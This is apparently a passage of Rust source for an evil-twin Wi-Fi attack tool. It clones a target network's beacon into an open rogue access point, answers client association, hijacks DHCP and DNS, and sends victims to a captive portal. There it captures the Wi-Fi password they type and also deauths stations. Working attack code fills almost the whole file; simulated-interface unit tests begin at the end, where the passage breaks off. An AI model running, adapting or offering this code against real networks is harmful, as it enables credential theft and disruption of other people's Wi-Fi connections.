//! PortalAP: the open rogue twin's beacon + mgmt responder + the captive-portal
//! data path (`campaigns/portal/responder.py`).
//!
//! FakeAP / EnterpriseAP shaped (EAPHammer-PARITY 3.2, ADR 3): it clones the
//! target's beacon into an OPEN twin (RSN/WPA stripped, privacy capability
//! cleared), answers probe/auth/assoc, and - instead of a 4-way - runs the
//! pure-Rust DHCP/DNS/HTTP server ([`crate::portal::netstack`]) over the
//! LLC/SNAP payload of every unprotected data frame an associated station
//! sends. A client that associates gets an address, its DNS is hijacked to the
//! twin, its captive probes are redirected to the portal page, and the password
//! it types is handed to `on_psk` for verification + save.
//!
//! Three integration traps this module is built around:
//!
//! * **(a)** portal data frames must be handled *before* the `type_id == 2`
//!   stray-data branch, or an associated client mid-portal gets deauthed as "a
//!   data frame from a STA not associated".
//! * **(b)** the twin is OPEN: no M1, no EAPOL, no 4-way. EAPOL/EAP frames are
//!   ignored, and the assoc response advertises ESS without the privacy bit so
//!   the client goes straight to DHCP.
//! * **(c)** only ToDS, unprotected data from an *associated* client reaches
//!   the netstack; our own FromDS injections are excluded by the DS-bit guard.
//!   A stray data frame from a non-associated STA is deauthed reason 7 like
//!   FakeAP -- unless `stray_deauth` is off: on a same-BSSID twin the card
//!   hears the real AP's clients too (Addr1 is the shared BSSID), so every one
//!   of their data frames would draw a reason-7 kick. The campaign disables it
//!   for same-BSSID twins; [`crate::portal::steering::PortalSteering`] owns
//!   those kicks, capped and cadenced.
//!
//! Emits nothing to the UI: the campaign polls [`PortalAp::stats`] and receives
//! `on_psk` callbacks.
//!
//! Typed differences from the baseline (plan §41.9, ADR-0002):
//! - The baseline's asyncio beacon task + RX callback become a bounded RX
//!   queue the interface's callback feeds and the campaign's worker thread
//!   drains via [`PortalAp::pump`]; beacon cadence is deadline-checked in the
//!   same loop. No async runtime, no second thread.
//! - The baseline's `_tx` (fire-and-forget task per frame) becomes a blocking
//!   `send_no_wait` on the campaign thread; a TX failure is logged and the
//!   responder keeps serving (the baseline's task swallowed it the same way).
//! - `on_rx` is [`PortalAp::handle_packet`], taking the leased interface for
//!   injection; tests drive it directly over parsed frames, exactly as the
//!   baseline's tests do.
//! - The TCP ISN comes from a per-netstack counter instead of `os.urandom(4)`
//!   (no RNG dependency in this crate's netstack); the portal never does
//!   crypto over it, so predictability costs nothing here.

use std::collections::{BTreeMap, BTreeSet, VecDeque};
use std::sync::{Arc, Condvar, Mutex, MutexGuard};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use wifit3_protocol::ap::{auth_resp, beacon_clone};
use wifit3_protocol::deauth::build_deauth;
use wifit3_protocol::error::Result as ProtocolResult;
use wifit3_protocol::ie::{ext_rates_ie, iter_information_elements, rates_ie};
use wifit3_protocol::mac::{BROADCAST_MAC, header_len, mac_header, mac_to_str};
use wifit3_protocol::packet::{Packet, PacketBody};
use wifit3_protocol::wpa::is_valid_psk;
use wifit3_types::dot11::SAE_AKM_SUITES;
use wifit3_types::newtypes::Channel;
use wifit3_wireless::radio::{RadioInterface, RxCallback};

use crate::portal::netstack::{LLC_SNAP, LLC_SNAP_PREFIX, PortalNet, PskHandler, Reply};
use crate::portal::templates::PortalTemplates;

/// 100 TU in microseconds (the baseline's `_BEACON_PERIOD_S`).
const BEACON_PERIOD: Duration = Duration::from_micros(102_400);
/// 24B MAC header + timestamp, interval, capability.
const BEACON_BODY: usize = 36;
const CAPABILITY_OFFSET: usize = 34;
const CAP_PRIVACY_BIT: u16 = 0x0010;
/// OPEN BSS capability: ESS only, no privacy bit (trap (b)).
const OPEN_CAPABILITY: u16 = 0x0001;
const AID_FIELD_BITS: u16 = 0xC000;
/// Beacon-only: a probe response omits it.
const ELEMID_TIM: u8 = 0x05;
const ELEMID_RSN: u8 = 0x30;
const ELEMID_RSNXE: u8 = 0xF4;
const ELEMID_VENDOR: u8 = 0xDD;
/// OUI 00-50-f2, OUI type 2: keep in an open twin.
const WMM_OUI_TYPE: [u8; 4] = [0x00, 0x50, 0xF2, 0x02];
const STATUS_INVALID_PMKID: u16 = 53;
const STATUS_NOT_SUPPORTED_AUTH_ALG: u16 = 13;
const AUTH_ALG_SAE: u16 = 3;
/// Class-3 frame from a nonassociated STA (FakeAP parity).
const DEAUTH_REASON_STRAY: u16 = 7;
/// Type 2 (data), FromDS, no QoS/HT: the frames we inject.
const DATA_FC: [u8; 2] = [0x08, 0x02];

/// Bounded RX queue length (drops the oldest frame on overflow), the
/// [`wifit3_wireless::station::WlanTransport`] convention.
const RX_QUEUE_SIZE: usize = 64;

// The baseline PortalNet __init__ defaults the responder never overrides.
const TWIN_NETMASK: [u8; 4] = [255, 255, 255, 0];
const TWIN_POOL: (u8, u8) = (2, 254);
const TWIN_LEASE_S: u32 = 3600;
const TWIN_HTTP_PORT: u16 = 80;

/// The campaign's PSK hook: `(client_mac, psk)` → verdict (verified / wrong /
/// no handshake to judge against) that picks the result page.
pub type PskFn = Arc<dyn Fn([u8; 6], &str) -> Option<bool> + Send + Sync>;
/// Injectable wall clock for `last_activity` stamps (the baseline's `clock`).
pub type ClockFn = Arc<dyn Fn() -> f64 + Send + Sync>;

/// Where a client sits in the association ladder.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
#[repr(u8)]
pub enum PortalClientPhase {
    Authed = 1,
    Assocs = 2,
}

/// One station's portal progress (the baseline's `PortalClientProgress`).
#[derive(Debug, Clone)]
pub struct PortalClientProgress {
    pub phase: PortalClientPhase,
    /// The twin-leased address, once DHCP committed one: the steering pass's
    /// "this station is on the twin" marker.
    pub ip: Option<String>,
    pub psk_submissions: u64,
    pub captured: bool,
    pub last_activity: f64,
}

impl PortalClientProgress {
    fn new(phase: PortalClientPhase) -> Self {
        Self { phase, ip: None, psk_submissions: 0, captured: false, last_activity: 0.0 }
    }
}

/// The responder's whole observable state (the baseline's `PortalApStats`).
#[derive(Debug, Clone, Default)]
pub struct PortalApStats {
    pub probes_direct: u64,
    pub probes_wildcard: u64,
    pub auth: u64,
    pub assoc: u64,
    pub psk_submissions: u64,
    pub clients: BTreeMap<String, PortalClientProgress>,
}

impl PortalApStats {
    /// Stations that submitted a password (the baseline's `captured` property).
    pub fn captured(&self) -> usize {
        self.clients.values().filter(|c| c.captured).count()
    }
}

/// The tunables [`PortalAp::new`] takes (the baseline's keyword-only args).
#[derive(Default)]
pub struct PortalApOptions {
    /// The twin's data-path address; the baseline defaults to `10.42.42.1`.
    pub twin_ip: [u8; 4],
    /// Where a verified client is sent after capture.
    pub redirect_url: String,
    /// Stray ToDS data deauth; off on a same-BSSID twin (trap (c)).
    pub stray_deauth: bool,
    pub on_psk: Option<PskFn>,
    pub templates: Option<PortalTemplates>,
    pub clock: Option<ClockFn>,
}

impl PortalApOptions {
    /// The baseline's defaults: `10.42.42.1`, no redirect, stray deauth on.
    /// (`bool::default()` is false; the baseline's `stray_deauth` is True.)
    pub fn new() -> Self {
        Self { twin_ip: [10, 42, 42, 1], stray_deauth: true, ..Self::default() }
    }
}

/// The target's beacon rewritten as an OPEN 20 MHz twin: `beacon_clone` does
/// the channel / rate / BSSID work, then the RSN + RSNXE + every non-WMM
/// vendor IE is stripped and the privacy capability bit cleared, so a client
/// sees an open network and goes straight to DHCP.
pub fn open_beacon_clone(
    real_beacon: &[u8],
    decoy_channel: i32,
    bssid: Option<&[u8]>,
) -> ProtocolResult<Vec<u8>> {
    let twin = beacon_clone(real_beacon, decoy_channel, bssid)?;
    let mut head = twin[..BEACON_BODY.min(twin.len())].to_vec();
    if head.len() >= CAPABILITY_OFFSET + 2 {
        let capability = u16::from_le_bytes([head[CAPABILITY_OFFSET], head[CAPABILITY_OFFSET + 1]]);
        head[CAPABILITY_OFFSET..CAPABILITY_OFFSET + 2]
            .copy_from_slice(&(capability & !CAP_PRIVACY_BIT).to_le_bytes());
    }
    let mut kept = Vec::new();
    for (tag_id, body, elem) in iter_information_elements(&twin, BEACON_BODY) {
        if tag_id == ELEMID_RSN || tag_id == ELEMID_RSNXE {
            continue;
        }
        if tag_id == ELEMID_VENDOR {
            // WPA / WPS / PMKID and friends: not on an open BSS; WMM stays.
            if body.len() >= 4 && body[..4] == WMM_OUI_TYPE {
                kept.extend_from_slice(elem);
            }
            continue;
        }
        kept.extend_from_slice(elem);
    }
    head.extend_from_slice(&kept);
    Ok(head)
}

/// (Re)Association Response for an OPEN BSS: capability = ESS only (no privacy
/// bit), then the client's rates and the twin's WMM element. `status` non-zero
/// refuses (SAE on open).
#[allow(clippy::too_many_arguments)]
pub fn open_assoc_resp(
    bssid: &[u8],
    client: &[u8],
    channel: i32,
    aid: u16,
    status: u16,
    reassoc: bool,
    twin_beacon: &[u8],
) -> Vec<u8> {
    let fc = if reassoc { [0x30, 0x00] } else { [0x10, 0x00] };
    let mut out = mac_header(fc, client, bssid, bssid, [0, 0]);
    out.extend_from_slice(&OPEN_CAPABILITY.to_le_bytes());
    out.extend_from_slice(&status.to_le_bytes());
    out.extend_from_slice(&(aid | AID_FIELD_BITS).to_le_bytes());
    out.extend_from_slice(&rates_ie(channel));
    out.extend_from_slice(&ext_rates_ie(channel));
    out.extend_from_slice(&wmm_ie(twin_beacon));
    out
}

/// The twin beacon's WMM vendor element, if it carries one.
fn wmm_ie(twin_beacon: &[u8]) -> Vec<u8> {
    for (tag_id, body, elem) in iter_information_elements(twin_beacon, BEACON_BODY) {
        if tag_id == ELEMID_VENDOR && body.len() >= 4 && body[..4] == WMM_OUI_TYPE {
            return elem.to_vec();
        }
    }
    Vec::new()
}

/// `(ethertype, payload)` from the LLC/SNAP header at/after the MAC header,
/// sliding a 16-byte window the way the parser does for DMA padding. `None`
/// when absent.
fn llc_snap(raw: &[u8], hl: usize) -> Option<(u16, &[u8])> {
    if hl > raw.len() {
        return None;
    }
    let window = &raw[hl..(hl + 16).min(raw.len())];
    let idx = window.windows(3).position(|w| w == LLC_SNAP_PREFIX)?;
    if idx + 8 > window.len() {
        return None;
    }
    // SNAP: OUI must be 00-00-00 (IP).
    if window[idx + 3..idx + 6] != [0x00, 0x00, 0x00] {
        return None;
    }
    let ethertype = u16::from_be_bytes([window[idx + 6], window[idx + 7]]);
    Some((ethertype, &raw[hl + idx + 8..]))
}

/// The twin beacon as a probe response: same fixed fields and elements minus
/// the TIM. Addr1 is zeroed; the client is spliced in per probe.
fn probe_resp_from(beacon: &[u8]) -> Vec<u8> {
    let mut out = vec![0x50, 0x00];
    if beacon.len() >= 4 {
        out.extend_from_slice(&beacon[2..4]);
    }
    out.extend_from_slice(&[0u8; 6]);
    if beacon.len() > 10 {
        out.extend_from_slice(&beacon[10..36.min(beacon.len())]);
    }
    for (tag, _body, elem) in iter_information_elements(beacon, BEACON_BODY) {
        if tag != ELEMID_TIM {
            out.extend_from_slice(elem);
        }
    }
    out
}

/// Bounded packet queue bridging the interface's RX callback (any thread) and
/// the campaign worker's [`PortalAp::pump`] (one thread); the
/// [`wifit3_wireless::station::WlanTransport`] pattern.
struct RxQueue {
    frames: Mutex<VecDeque<Packet>>,
    ready: Condvar,
}

impl RxQueue {
    fn new() -> Self {
        Self { frames: Mutex::new(VecDeque::new()), ready: Condvar::new() }
    }

    fn push(&self, packet: Packet) {
        let mut frames = self.frames.lock().unwrap_or_else(|p| p.into_inner());
        if frames.len() >= RX_QUEUE_SIZE {
            frames.pop_front();
        }
        frames.push_back(packet);
        self.ready.notify_all();
    }

    fn recv_until(&self, deadline: Instant) -> Option<Packet> {
        let mut frames = self.frames.lock().unwrap_or_else(|p| p.into_inner());
        loop {
            if let Some(packet) = frames.pop_front() {
                return Some(packet);
            }
            let now = Instant::now();
            if now >= deadline {
                return None;
            }
            let (guard, status) =
                self.ready.wait_timeout(frames, deadline - now).unwrap_or_else(|p| p.into_inner());
            frames = guard;
            if status.timed_out() && frames.is_empty() {
                return None;
            }
        }
    }
}

/// One open rogue BSS: beacon cadence, mgmt responder, and the per-station
/// portal data path.
///
/// `on_psk` fires with `(client_mac, psk)` for every password the portal form
/// captures and returns an `Option<bool>` verdict (True verified-correct,
/// False verified-wrong, None no handshake to judge against) that picks the
/// result page. `templates` renders the pages; `twin_ip` / `redirect_url`
/// configure the data path.
pub struct PortalAp {
    bssid: [u8; 6],
    ssid_bytes: Vec<u8>,
    channel: Channel,
    twin_beacon: Vec<u8>,
    stray_deauth: bool,
    on_psk: Option<PskFn>,
    clock: Option<ClockFn>,
    stats: Arc<Mutex<PortalApStats>>,
    net: PortalNet,
    seq: BTreeMap<[u8; 6], u16>,
    probe_resp: Vec<u8>,
    rx: Arc<RxQueue>,
    rx_id: Option<u64>,
    in_active_monitor: bool,
    running: bool,
    last_beacon: Option<Instant>,
    beacon_failing: bool,
}

impl PortalAp {
    pub fn new(
        bssid: [u8; 6],
        ssid_bytes: Vec<u8>,
        channel: Channel,
        twin_beacon: Vec<u8>,
        options: PortalApOptions,
    ) -> Self {
        let stats = Arc::new(Mutex::new(PortalApStats::default()));
        // The netstack's PSK hook is the baseline's `_client_psk`: validate,
        // book stats, then hand a valid password to the campaign.
        let psk_handler: PskHandler = {
            let stats = Arc::clone(&stats);
            let on_psk = options.on_psk.clone();
            Box::new(move |mac, psk| book_psk(&stats, on_psk.as_ref(), mac, psk))
        };
        let net = PortalNet::new(
            options.twin_ip,
            bssid,
            TWIN_NETMASK,
            TWIN_POOL,
            TWIN_LEASE_S,
            TWIN_HTTP_PORT,
            Some(psk_handler),
            None,
            None,
            options.redirect_url,
            options.templates,
        );
        let probe_resp = probe_resp_from(&twin_beacon);
        Self {
            bssid,
            ssid_bytes,
            channel,
            twin_beacon,
            stray_deauth: options.stray_deauth,
            on_psk: options.on_psk,
            clock: options.clock,
            stats,
            net,
            seq: BTreeMap::new(),
            probe_resp,
            rx: Arc::new(RxQueue::new()),
            rx_id: None,
            in_active_monitor: false,
            running: false,
            last_beacon: None,
            beacon_failing: false,
        }
    }

    // ----- lifecycle ---------------------------------------------------------

    /// Tune, enter active monitor, subscribe to RX and put the first beacon on
    /// the air: the twin exists the moment `start` returns, not one beacon
    /// period later.
    pub fn start(&mut self, iface: &mut dyn RadioInterface) -> std::io::Result<()> {
        if iface.current_channel() != self.channel {
            iface.set_channel(self.channel)?;
        }
        let active = iface.set_fake_mac(self.bssid, Some(self.bssid))?;
        self.in_active_monitor = active.is_some();
        let rx = Arc::clone(&self.rx);
        let callback: RxCallback = Arc::new(move |packet: Packet| rx.push(packet));
        self.rx_id = Some(iface.register_rx_callback(callback));
        self.running = true;
        self.last_beacon = Some(Instant::now());
        self.send_beacon(iface);
        tracing::info!(
            "portal: twin up on CH {} as {}, stray-deauth {}",
            self.channel.get(),
            mac_to_str(&self.bssid),
            if self.stray_deauth { "on" } else { "off (same-BSSID)" }
        );
        Ok(())
    }

    /// Idempotent teardown: drop the RX hook, clear the fake MAC. Best-effort:
    /// a card that vanished mid-campaign errors on its last control transfer,
    /// and that must not crash the campaign.
    pub fn stop(&mut self, iface: &mut dyn RadioInterface) {
        self.running = false;
        if let Some(id) = self.rx_id.take() {
            iface.unregister_rx_callback(id);
        }
        self.seq.clear();
        if self.in_active_monitor {
            self.in_active_monitor = false;
            if let Err(error) = iface.clear_fake_mac() {
                tracing::error!("PortalAP: clear_fake_mac failed (card gone?): {error}");
            }
        }
    }

    /// True between a successful [`PortalAp::start`] and [`PortalAp::stop`].
    pub fn running(&self) -> bool {
        self.running
    }

    /// Whether stray ToDS data draws a reason-7 kick (off on a same-BSSID
    /// twin; [`crate::portal::steering::PortalSteering`] owns those kicks).
    pub fn stray_deauth(&self) -> bool {
        self.stray_deauth
    }

    // ----- the campaign loop's cadence ---------------------------------------

    /// Drain queued RX frames for up to `timeout`, answering each like the
    /// baseline's `on_rx`. A no-op once [`PortalAp::stop`] ran (the baseline's
    /// RX callback was unregistered then, so no frame reached `on_rx`).
    pub fn pump(&mut self, iface: &mut dyn RadioInterface, timeout: Duration) {
        if !self.running {
            return;
        }
        let deadline = Instant::now() + timeout;
        while let Some(packet) = self.rx.recv_until(deadline) {
            self.handle_packet(iface, &packet);
        }
    }

    /// Time until the next periodic beacon is due (for the pump's timeout).
    pub fn beacon_wait(&self, now: Instant) -> Duration {
        match self.last_beacon {
            Some(last) => BEACON_PERIOD.saturating_sub(now.duration_since(last)),
            None => Duration::ZERO,
        }
    }

    /// Send the restamped twin beacon once the 100 TU period elapsed. A no-op
    /// once stopped (the baseline cancelled the beacon task on `stop`).
    pub fn maybe_beacon(&mut self, iface: &mut dyn RadioInterface, now: Instant) {
        if !self.running {
            return;
        }
        let due = self.last_beacon.is_none_or(|last| now.duration_since(last) >= BEACON_PERIOD);
        if due {
            self.last_beacon = Some(now);
            self.send_beacon(iface);
        }
    }

    fn send_beacon(&mut self, iface: &mut dyn RadioInterface) {
        let frame = self.restamp(&self.twin_beacon);
        match iface.send_no_wait(&frame) {
            Ok(()) => self.beacon_failing = false,
            Err(error) => {
                // One log per run of failures, not 10/s.
                if !self.beacon_failing {
                    tracing::error!("PortalAP beacon send failed; still beaconing: {error}");
                }
                self.beacon_failing = true;
            }
        }
    }

    fn restamp(&self, beacon: &[u8]) -> Vec<u8> {
        let micros =
            SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_micros() as u64).unwrap_or(0);
        let mut out = Vec::with_capacity(beacon.len());
        out.extend_from_slice(&beacon[..24.min(beacon.len())]);
        out.extend_from_slice(&micros.to_le_bytes());
        if beacon.len() > 32 {
            out.extend_from_slice(&beacon[32..]);
        }
        out
    }

    // ----- responder (sync; injects via `tx`) ---------------------------------

    /// One received frame: the baseline's `on_rx`. Trap (a): the portal branch
    /// comes BEFORE the stray-data branch. Trap (c): only ToDS, unprotected
    /// data from an associated client reaches the netstack.
    pub fn handle_packet(&mut self, iface: &mut dyn RadioInterface, pkt: &Packet) {
        let raw = &pkt.base.raw;
        if raw.len() < 24 {
            return;
        }
        let mut client = [0u8; 6];
        client.copy_from_slice(&raw[10..16]); // addr2 = the transmitter
        if pkt.base.type_label == "eapol" || pkt.base.type_label == "eap" {
            return; // open twin: no handshake, ignore
        }
        if pkt.base.type_id == 2 {
            if pkt.base.to_ds && !pkt.base.from_ds && raw[4..10] == self.bssid {
                if raw[1] & 0x40 != 0 {
                    return; // Protected: encrypted traffic to the real AP
                }
                if self.is_associated(&client) {
                    self.on_portal_data(iface, &client, raw);
                } else if self.stray_deauth {
                    self.on_stray_data(iface, &client);
                }
            }
            return;
        }
        if pkt.base.type_id != 0 {
            return;
        }
        let subtype = pkt.base.subtype_id;
        if subtype == 0x04 {
            self.on_probe(iface, pkt, &client);
        } else if raw[4..10] == self.bssid {
            // auth/assoc must be addressed to us
            if subtype == 0x0B {
                self.on_auth(iface, raw, &client);
            } else if subtype == 0x00 || subtype == 0x02 {
                self.on_assoc(iface, pkt, &client);
            }
        }
    }

    fn is_associated(&self, client: &[u8; 6]) -> bool {
        self.lock_stats()
            .clients
            .get(&mac_to_str(client))
            .is_some_and(|rec| rec.phase >= PortalClientPhase::Assocs)
    }

    /// Deauth a data frame from a STA not associated with us, reason 7
    /// (FakeAP parity).
    fn on_stray_data(&self, iface: &mut dyn RadioInterface, client: &[u8; 6]) {
        tx(
            iface,
            build_deauth(client, &self.bssid, &self.bssid, DEAUTH_REASON_STRAY, false, [0, 0]),
            "stray deauth",
        );
    }

    fn on_probe(&mut self, iface: &mut dyn RadioInterface, pkt: &Packet, client: &[u8; 6]) {
        let ssid = pkt.base.ssid_bytes.as_deref().unwrap_or(b"");
        {
            let mut stats = self.lock_stats();
            if ssid.is_empty() {
                stats.probes_wildcard += 1; // wildcard: an empty SSID element
            } else if ssid == self.ssid_bytes.as_slice() {
                stats.probes_direct += 1;
            } else {
                return;
            }
        }
        let mut frame = self.restamp(&self.probe_resp);
        frame[4..10].copy_from_slice(client);
        tx(iface, frame, "probe response");
    }

    fn on_auth(&mut self, iface: &mut dyn RadioInterface, raw: &[u8], client: &[u8; 6]) {
        {
            let mut stats = self.lock_stats();
            stats.auth += 1;
        }
        let algorithm = raw.get(24..26).map(|b| u16::from_le_bytes([b[0], b[1]])).unwrap_or(0);
        if algorithm == AUTH_ALG_SAE {
            // Refuse SAE as an open AP without it does (hostapd: sequence 2,
            // status 13).
            tx(
                iface,
                auth_resp(&self.bssid, client, AUTH_ALG_SAE, STATUS_NOT_SUPPORTED_AUTH_ALG),
                "auth response",
            );
            return;
        }
        self.advance(&mac_to_str(client), PortalClientPhase::Authed);
        tx(iface, auth_resp(&self.bssid, client, 0, 0), "auth response");
    }

    fn on_assoc(&mut self, iface: &mut dyn RadioInterface, pkt: &Packet, client: &[u8; 6]) {
        {
            let mut stats = self.lock_stats();
            stats.assoc += 1;
        }
        let reassoc = pkt.base.subtype_id == 0x02;
        let akm = match &pkt.body {
            PacketBody::AssocRequest { assoc_akm } => *assoc_akm,
            _ => None,
        };
        let channel = i32::from(self.channel.get());
        if akm.is_some_and(|akm| SAE_AKM_SUITES.contains(&akm)) {
            // SAE after our open auth means a cached SAE key we don't hold:
            // refuse it.
            tx(
                iface,
                open_assoc_resp(
                    &self.bssid,
                    client,
                    channel,
                    1,
                    STATUS_INVALID_PMKID,
                    reassoc,
                    &self.twin_beacon,
                ),
                "assoc response",
            );
            return;
        }
        // Trap (b): the open path - no M1, the client goes straight to DHCP
        // after this.
        self.advance(&mac_to_str(client), PortalClientPhase::Assocs);
        tx(
            iface,
            open_assoc_resp(&self.bssid, client, channel, 1, 0, reassoc, &self.twin_beacon),
            "assoc response",
        );
    }

    // ----- the portal data path -------------------------------------------------

    fn on_portal_data(&mut self, iface: &mut dyn RadioInterface, client: &[u8; 6], raw: &[u8]) {
        let hl = header_len(raw[0], raw[1]);
        let Some((ethertype, payload)) = llc_snap(raw, hl) else {
            return;
        };
        let reply = self.net.on_packet(*client, ethertype, payload);
        // The DHCP lease is the reliable "this station actually joined the
        // twin" marker: on a same-BSSID twin we also answer auth/assoc
        // addressed to the real AP, so the phase alone would misclassify
        // real-AP clients. The steering pass reads it.
        let lease = self.net.lease_for(client);
        {
            let mut stats = self.lock_stats();
            if let Some(rec) = stats.clients.get_mut(&mac_to_str(client)) {
                rec.ip = lease.map(|ip| format!("{}.{}.{}.{}", ip[0], ip[1], ip[2], ip[3]));
                if let Some(clock) = &self.clock {
                    rec.last_activity = clock();
                }
            }
        }
        if let Some(reply) = reply {
            let frame = self.build_data_frame(*client, &reply);
            tx(iface, frame, "portal data");
        }
    }

    fn build_data_frame(&mut self, client: [u8; 6], reply: &Reply) -> Vec<u8> {
        let addr1 = if reply.broadcast { BROADCAST_MAC } else { client };
        let mut hdr = mac_header(DATA_FC, &addr1, &self.bssid, &self.bssid, [0, 0]);
        let seq = (self.seq.get(&client).copied().unwrap_or(0) + 1) & 0x0FFF;
        self.seq.insert(client, seq);
        hdr[22..24].copy_from_slice(&(seq << 4).to_le_bytes());
        let mut out = hdr;
        out.extend_from_slice(LLC_SNAP);
        out.extend_from_slice(&reply.ethertype.to_be_bytes());
        out.extend_from_slice(&reply.payload);
        out
    }

    // ----- PSK hook --------------------------------------------------------------

    /// The netstack's PSK hook, callable directly (the baseline's
    /// `_client_psk`): reject malformed input without booking it, then hand a
    /// valid password to the campaign. The verdict picks the page.
    pub fn client_psk(&self, mac: [u8; 6], psk: &str) -> Option<bool> {
        book_psk(&self.stats, self.on_psk.as_ref(), mac, psk)
    }

    // ----- state helpers ----------------------------------------------------------

    /// A snapshot of the stats (the campaign's status line and steering read it).
    pub fn stats(&self) -> PortalApStats {
        self.lock_stats().clone()
    }

    /// The stations the twin has leased an address to: excluded from steering.
    pub fn leased_clients(&self) -> BTreeSet<String> {
        self.lock_stats()
            .clients
            .iter()
            .filter(|(_, rec)| rec.ip.is_some())
            .map(|(mac, _)| mac.clone())
            .collect()
    }

    fn advance(&self, client: &str, phase: PortalClientPhase) {
        let mut stats = self.lock_stats();
        match stats.clients.get_mut(client) {
            None => {
                stats.clients.insert(client.to_string(), PortalClientProgress::new(phase));
            }
            Some(rec) => {
                if phase > rec.phase {
                    rec.phase = phase;
                }
            }
        }
    }

    fn lock_stats(&self) -> MutexGuard<'_, PortalApStats> {
        self.stats.lock().unwrap_or_else(|poisoned| poisoned.into_inner())
    }
}

/// The baseline's `_client_psk`, shared by the netstack handler and the direct
/// [`PortalAp::client_psk`] entry.
fn book_psk(
    stats: &Arc<Mutex<PortalApStats>>,
    on_psk: Option<&PskFn>,
    mac: [u8; 6],
    psk: &str,
) -> Option<bool> {
    if !is_valid_psk(psk) || psk.contains(['\r', '\n', '\0']) {
        return Some(false);
    }
    let on_psk = on_psk?;
    let cs = mac_to_str(&mac);
    {
        let mut stats = stats.lock().unwrap_or_else(|poisoned| poisoned.into_inner());
        stats
            .clients
            .entry(cs.clone())
            .or_insert_with(|| PortalClientProgress::new(PortalClientPhase::Assocs));
    }
    let verdict = on_psk(mac, psk);
    {
        let mut stats = stats.lock().unwrap_or_else(|poisoned| poisoned.into_inner());
        if let Some(rec) = stats.clients.get_mut(&cs) {
            rec.psk_submissions += 1;
            rec.captured = true;
        }
        stats.psk_submissions += 1;
    }
    verdict
}

/// Inject one frame; a failure is logged and the responder keeps serving (the
/// baseline's fire-and-forget task swallowed it the same way).
fn tx(iface: &mut dyn RadioInterface, frame: Vec<u8>, what: &str) {
    if let Err(error) = iface.send_no_wait(&frame) {
        tracing::error!("PortalAP {what} send failed; still serving: {error}");
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::portal::netstack;
    use wifit3_protocol::eapol::{LLC_SNAP_EAPOL, data_header, eapol_key};
    use wifit3_protocol::ie::{TIM_IE, ds_param_ie, generic_rsn_ie, ssid_ie};
    use wifit3_protocol::parser::WlanFrameParser;

    const BSSID: [u8; 6] = [0x94, 0x83, 0xc4, 0x8c, 0x3f, 0x78];
    const BSSID_OTHER: [u8; 6] = [0x94, 0x83, 0xc4, 0x8c, 0x3f, 0x79];
    const CLIENT: [u8; 6] = [0x02, 0xaa, 0xbb, 0xcc, 0xdd, 0xee];
    const CLIENT2: [u8; 6] = [0x02, 0xaa, 0xbb, 0xcc, 0xdd, 0x02];
    const SSID: &str = "GL-Test";
    const TWIN_IP: [u8; 4] = [10, 42, 42, 1];
    const CLIENT_IP: [u8; 4] = [10, 42, 42, 23];

    fn beacon() -> Vec<u8> {
        let mut out = vec![0x80, 0x00, 0x00, 0x00];
        out.extend_from_slice(&BROADCAST_MAC);
        out.extend_from_slice(&BSSID);
        out.extend_from_slice(&BSSID);
        out.extend_from_slice(&[0x00, 0x00]); // sequence
        out.extend_from_slice(&0u64.to_le_bytes()); // timestamp
        out.extend_from_slice(&100u16.to_le_bytes()); // beacon interval
        out.extend_from_slice(&0x0411u16.to_le_bytes()); // ESS + privacy + short slot
        out.extend_from_slice(&ssid_ie(SSID.as_bytes()));
        out.extend_from_slice(&rates_ie(11));
        out.extend_from_slice(&ds_param_ie(11));
        out.extend_from_slice(&TIM_IE);
        out.extend_from_slice(&generic_rsn_ie());
        out.extend_from_slice(&[0xf4, 0x02, 0x01, 0x00]); // RSNXE
        out.extend_from_slice(&[0xdd, 0x05, 0x00, 0x50, 0xf2, 0x01, 0x01]); // WPA vendor
        out.extend_from_slice(&[0xdd, 0x07, 0x00, 0x50, 0xf2, 0x02, 0x01, 0x01, 0x80]); // WMM
        out
    }

    /// A recording interface: every frame the twin injects lands here.
    #[derive(Clone, Default)]
    struct SimIface {
        sent: Arc<Mutex<Vec<Vec<u8>>>>,
        channel: Arc<Mutex<u8>>,
        channel_calls: Arc<Mutex<Vec<u8>>>,
        fake_mac_clears: Arc<Mutex<usize>>,
        subs: Arc<Mutex<Vec<RxCallback>>>,
        fake_mac_returns: bool,
    }

    impl SimIface {
        fn new(channel: u8) -> Self {
            // The baseline's fake defaults to answering set_fake_mac.
            Self {
                channel: Arc::new(Mutex::new(channel)),
                fake_mac_returns: true,
                ..Self::default()
            }
        }
        fn sent(&self) -> Vec<Vec<u8>> {
            self.sent.lock().unwrap().clone()
        }
        fn current_channel(&self) -> u8 {
            *self.channel.lock().unwrap()
        }
    }

    impl RadioInterface for SimIface {
        fn name(&self) -> &str {
            "card0"
        }
        fn current_channel(&self) -> Channel {
            Channel::new(*self.channel.lock().unwrap())
        }
        fn set_channel(&mut self, channel: Channel) -> std::io::Result<()> {
            self.channel_calls.lock().unwrap().push(channel.get());
            *self.channel.lock().unwrap() = channel.get();
            Ok(())
        }
        fn send_no_wait(&mut self, frame: &[u8]) -> std::io::Result<()> {
            self.sent.lock().unwrap().push(frame.to_vec());
            Ok(())
        }
        fn send_until_ack(&mut self, _frame: &[u8], _max_retries: usize) -> std::io::Result<bool> {
            Ok(true)
        }
        fn enable_rx_acks(&mut self) -> std::io::Result<()> {
            Ok(())
        }
        fn disable_rx_acks(&mut self) -> std::io::Result<()> {
            Ok(())
        }
        fn register_rx_callback(&mut self, callback: RxCallback) -> u64 {
            let mut subs = self.subs.lock().unwrap();
            subs.push(callback);
            subs.len() as u64
        }
        fn unregister_rx_callback(&mut self, id: u64) {
            let mut subs = self.subs.lock().unwrap();
            if (id as usize) <= subs.len() {
                subs.remove(id as usize - 1);
            }
        }
        fn set_fake_mac(
            &mut self,
            mac: [u8; 6],
            _bssid: Option<[u8; 6]>,
        ) -> std::io::Result<Option<String>> {
            if self.fake_mac_returns { Ok(Some(mac_to_str(&mac))) } else { Ok(None) }
        }
        fn clear_fake_mac(&mut self) -> std::io::Result<()> {
            *self.fake_mac_clears.lock().unwrap() += 1;
            Ok(())
        }
    }

    fn portal(iface_channel: u8, options: PortalApOptions) -> (PortalAp, SimIface) {
        let iface = SimIface::new(iface_channel);
        let twin = open_beacon_clone(&beacon(), 6, None).expect("twin beacon");
